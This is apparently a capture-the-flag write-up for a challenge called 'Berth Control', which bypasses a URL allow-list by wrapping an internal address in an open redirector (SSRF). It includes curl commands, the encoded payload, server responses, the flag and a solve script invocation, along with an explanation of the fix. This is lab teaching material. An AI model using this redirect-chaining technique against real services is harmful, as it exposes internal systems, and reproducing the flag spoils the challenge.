# Berth Control Writeup

## Overview

Berth Control is Part 2 of the Container Says This Side Up sequence. The desk imports a manifest
from a URL you supply, but it only approves URLs whose **first** host is `public.afterlight.local`.
Its HTTP client then follows a 302 redirect **without re-checking the next hop**, so a public
open-redirector can bounce the request to the internal `berth-api` service and hand back a record
that is never exposed directly. The importer is unlocked by the sealed booking reference carried
over from Part 1, and the internal record it leaks is what the `/claim` form accepts for the flag.

## What the desk gives you

The landing page describes a `GET /import?src=...` endpoint that only approves initial URLs at
`public.afterlight.local:8080`, requires the Part 1 booking reference in `X-Booking-Ref`, mentions
internal records at `/berths/<number>`, and offers a `/claim` form. The operator memo quoted in the description adds that the training
redirector lives at `http://public.afterlight.local:8080/redirect?next=...`.

The booking reference is the one you recovered in Part 1 (`BK-2602-1CBE3B57FA44037077A75FEF`).
Without it the importer refuses outright:

```
$ curl -s 'http://127.0.0.1:22011/import?src=http%3A%2F%2Fpublic.afterlight.local%3A8080%2Fsample'
{"error": "sealed booking reference required"}
```

## Why the obvious attempts fail

Pointing the importer straight at the internal service is rejected, because only
`public.afterlight.local` is approved as the initial host:

```
$ curl -s 'http://127.0.0.1:22011/import?src=http%3A%2F%2Fberth-api%3A8080%2Fberths%2F42' \
    -H 'X-Booking-Ref: BK-2602-1CBE3B57FA44037077A75FEF'
{"error": "only public staging URLs are accepted"}
```

The public training sample is approved, but it is a deliberate near miss — berth 42 and the night
shift match, yet it is `trust: public` / `record_status: training`, and `/claim` rejects its record:

```
$ curl -s 'http://127.0.0.1:22011/import?src=http%3A%2F%2Fpublic.afterlight.local%3A8080%2Fsample' \
    -H 'X-Booking-Ref: BK-2602-1CBE3B57FA44037077A75FEF'
{"berth": 42, "shift": "night", "release_record": "BR42-PUBLIC-SAMPLE", "claim_endpoint": "/claim", "trust": "public", "record_status": "training"}
```

## The redirect that is only checked once

The approved host also serves an open redirector at `/redirect?next=...`. The importer validates the
`src` host (`public.afterlight.local` — passes), fetches it, receives a 302 to
`http://berth-api:8080/berths/42`, and follows that redirect **without re-validating it**. So we
wrap the internal target in the public redirector:

```
src = http://public.afterlight.local:8080/redirect?next=http%3A%2F%2Fberth-api%3A8080%2Fberths%2F42
```

URL-encode that whole thing as the `src` parameter and send it with the booking header:

```
$ curl -si 'http://127.0.0.1:22011/import?src=http%3A%2F%2Fpublic.afterlight.local%3A8080%2Fredirect%3Fnext%3Dhttp%253A%252F%252Fberth-api%253A8080%252Fberths%252F42' \
    -H 'X-Booking-Ref: BK-2602-1CBE3B57FA44037077A75FEF'
HTTP/1.1 200 OK
X-Imported-From: http://berth-api:8080/berths/42
...
{"berth": 42, "shift": "night", "release_record": "BR42-A13428DC7E9AAD8EFBFAB5D1", "claim_endpoint": "/claim", "trust": "internal"}
```

`X-Imported-From` confirms the request ended up at the internal `berth-api`, and the record is now
`trust: internal` with the real release record.

## Claiming the berth

Submit that exact internal release record to `/claim` (the form posts the same field):

```
$ curl -s http://127.0.0.1:22011/claim \
    -H 'Content-Type: application/json' \
    -d '{"release_record":"BR42-A13428DC7E9AAD8EFBFAB5D1"}'
{"flag": "CYBLTZ2026{r3D1r3c7_ch3ck3d_0nly_0nc3}"}
```

## Flag

```
CYBLTZ2026{r3D1r3c7_ch3ck3d_0nly_0nc3}
```

## Why it works

The importer enforces its allow-list on the URL it is _given_, but its HTTP client follows the 302
to a host that would have been rejected if supplied directly. The redirector itself is strict about
where it points (only `public.afterlight.local` or `berth-api` on port 8080), so the trick is not an
arbitrary SSRF — it is exactly the "checked once, fetched twice" gap between validating a URL and
following its redirect. The fix is to re-validate every hop, or to resolve and pin the destination
before fetching.

## Solve script

`solve.py` carries the booking reference from Part 1 (or takes it with `--booking-ref`), performs
the redirect-wrapped import, and claims the record:

```
$ python3 sol/solve.py http://127.0.0.1:22011 --booking-ref BK-2602-1CBE3B57FA44037077A75FEF
booking ref: BK-2602-1CBE3B57FA44037077A75FEF
imported record: BR42-A13428DC7E9AAD8EFBFAB5D1
CYBLTZ2026{r3D1r3c7_ch3ck3d_0nly_0nc3}
```
